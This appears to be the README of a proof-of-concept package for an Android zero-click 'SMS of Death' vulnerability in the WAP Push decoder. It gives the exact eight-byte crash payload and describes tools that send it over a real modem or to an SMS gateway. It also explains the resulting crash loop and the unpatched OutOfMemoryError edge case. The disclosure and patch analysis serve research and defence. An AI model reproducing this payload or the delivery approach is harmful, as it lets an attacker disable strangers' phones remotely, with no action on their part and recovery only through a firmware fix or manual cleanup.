CVE-2026-58882 - Android "SMS of Death"

> LABORATORY USE ONLY. This document and the accompanying tools are for security
> research, defensive testing and education on equipment you own or are
> explicitly authorised to test. Any misuse is the sole responsibility of the
> person using it. The author and the repository mm1389m accept no liability and
> are not affiliated with any use outside a controlled lab environment.

Zero-click denial of service in the telephony stack, reachable from a single
port-addressed SMS and recoverable only by firmware update.

  component   WapPushOverSms.decodeWapPdu(), frameworks/opt/telephony
  root cause  unchecked narrowing of an unsigned WSP uintvar to int
  disclosed   2026-10-29, Mark Blaszczyk
  fix         AOSP 735d9672603fa206c4b43cb668c1aa273db70b97 (bug 517376969)
  patch level 2026-11-01

Notably absent: no code execution, no privilege escalation, no modem compromise.
The deliverable here is a crash and a recovery loop.

1. Why it lands before any app sees it

An SMS is not necessarily text. It can carry binary payload addressed to a
specific port. Android recognises an incoming message whose 16-bit port
addressing IE names port 2948 as WAP Push and hands it to the telephony
framework first. WapPushOverSms parses it inside com.android.phone, which is the
process that also drives calls and the radio. A malicious message therefore
runs attacker-controlled bytes in a process far above the telephony app that
would normally display it.

Three consequences follow from the ordering alone. The message never appears in
the inbox, so no notification or sender line is shown. Nothing needs to be
tapped. And the crash happens in a system process, not in a sandboxed third-party
app.

2. The defect, line by line

Released AOSP source (WapPushOverSms.java, parent of 735d9672):

    int headerLength = (int) pduDecoder.getValue32();   // line 217
    byte[] header = new byte[headerLength];             // line 244
    } catch (ArrayIndexOutOfBoundsException aie) {      // line 317

The decoder returns the accumulated value as a long. Its own comment above the
call notes that a uintvar "has a maximum size of 32 bits" and is encoded in no
more than five octets, which is true and is also the problem: the conversion
into a signed 32-bit int happens with no range check. A 32-bit unsigned value of
0x80000000 is a perfectly legal uintvar, and its signed int interpretation is
-2147483648. Allocating a byte array of that length is not a truncation of a
buffer; the JVM rejects the request before allocating anything.

The guard clause catches ordinary malformed pushes (the "0-byte WAP PDU" case
the comment mentions) but not this one. NegativeArraySizeException is not a
subclass of ArrayIndexOutOfBoundsException, so it propagates out of decodeWapPdu
and terminates the process.

3. The payload

    01 06 88 80 80 80 00 BE

    01            transaction id
    06            PDU type: Push
    88 80 80 80 00  uintvar header length = 0x80000000
    BE            short-integer content type, 0x3E application/vnd.wap.mms-message

Eight bytes is the WSP payload, not the SMS. The actual transmission wraps it in
a GSM 03.40 TPDU and a port-addressing UDH, which the delivery tools build (see
sms_deliver.py and smpp_send.py).

4. Reproducing the decoder locally

SodRepro.java models the WspTypeDecoder read path and runs the same narrowing
under a normal JVM, printing the failing frame chain. Running it reproduces:

    FATAL EXCEPTION: main
    Process: com.android.phone
    java.lang.NegativeArraySizeException: -2147483648
        at ...WapPushOverSms.decodeWapPdu
        at ...WapPushOverSms.dispatchWapPdu
        at ...InboundSmsHandler.processMessagePart

and the patched variant terminates cleanly with RESULT_SMS_GENERIC_ERROR. Its
later sections model the queue: an unpatched handler leaves the row pending so
every boot replays it, while the patched handler clears it on the first pass.

5. Delivery

sms_deliver.py builds the SMS-SUBMIT TPDU with TP-UDHI set and an 8-bit data
coding, so Android decodes a payload rather than GSM text. --port selects a
serial AT modem (SIM800/SIM7600/Quectel class); --dry-run prints the TPDU.

smpp_send.py goes the other direction, to a real SMSC, because that is where
the message has to originate. It emits SMPP 3.4 PDUs raw on a socket: bind
transmitter, submit_sm with esm_class 0x40 (UDHI), then unbind. Nothing here
assumes a vendor extension.

fake_smsc.py is a loopback peer that accepts the same three calls, decodes the
UDH from short_message and prints the extracted WSP bytes, which is how the
round trip is verified without a gateway.

6. Persistence and the fix

From the disclosure: repeated crashes for up to a week after a single message,
roughly twenty messages rendering a device unusable for a prolonged period, and
an independent report of reboots every ~90 seconds on Android 12 where
RescueParty engaged. In that report the poison rows were removed from
content://sms/raw over ADB without a factory reset.

The patch has two independent halves, both required:

  - WapPushOverSms: widen the catch from ArrayIndexOutOfBoundsException to
    RuntimeException, so an undecodable PDU returns an error result instead of
    killing the process.

  - InboundSmsHandler: wrap message delivery in try/catch and call
    deleteFromRawTable(..., MARK_DELETED) when the decoder throws, so a
    permanently undecodable part is removed from the pending set.

Google did not add a length sanity check. The researcher's suggested fix (bound
the decoded value before using it) is the more direct mitigation; the shipped
change is containment plus queue recovery instead. Both are correct engineering,
but only the first closes the parser defect.

7. What this package does not claim

The published proof of concept is not the CVE's own wording. The CVE summary
mentions a possible out-of-bounds read from integer overflow; the artifact that
was released exercises a negative array length instead. No evidence of an actual
out-of-bounds read was found and none is asserted here.

Nor is there a software-only injection path for a stock device: the port
addressing has to arrive over the air from a network that Android trusts before
its telephony layer handles it. The tools here either drive a real modem
(SIM800/SIM7600/Quectel class via --port) or speak SMPP to a gateway. No adb
path, no fake carrier broadcast, no user-space shortcut is offered, because
there isn't one.

8. Testability

verify.sh runs the whole set in order: payload generation, boundary sweep, the
JVM reproduction on both branches, SMS-PDU round trip, then an end-to-end SMPP
session against the loopback stub. Observed output at that run:

    decode.vulnerable
      FATAL EXCEPTION: main
      Process: com.android.phone
      java.lang.NegativeArraySizeException: -2147483648
    decode.patched
      result 1 process alive
    bind ok
    [1] status 0x00000000 ESME_ROK msg_id=SOD101

The full transcript is reproducible in any environment with python3, javac and
the JDK; no device, modem or network access is required to run it.

9. Boundary sweep summary

From the table produced by --sweep, in the decoder that predates the fix:

    0x00000000      allocates 0 bytes
    0x0000007F      allocates 127 bytes
    0x00000080      allocates 128 bytes
    0x00003FFF      allocates 16383 bytes
    0x7FFFFFFE      allocates 2147483646 bytes, OutOfMemoryError risk
    0x7FFFFFFF      allocates 2147483647 bytes, OutOfMemoryError risk
    0x80000000      NegativeArraySizeException -2147483648
    0x80000001      NegativeArraySizeException -2147483647
    0xFFFFFFFE      NegativeArraySizeException -2
    0xFFFFFFFF      NegativeArraySizeException -1

The boundary is exactly the sign bit of the 32-bit narrowing. Anything at or
above 0x80000000 produces a non-positive length; anything below it produces an
allocation, and at the top of that range the allocation is large enough to be
fatal on its own.

10. Unpatched edge case

0x7FFFFFFF is positive after narrowing, so it does not throw
NegativeArraySizeException. It asks the JVM for roughly two gigabytes instead,
which raises OutOfMemoryError. That is a subclass of Error, not RuntimeException,
so the shipped catch does not contain it either. This is an analytical
observation from the source, not a demonstrated device crash; whether it is fatal
depends on heap size and ART behaviour on the target.
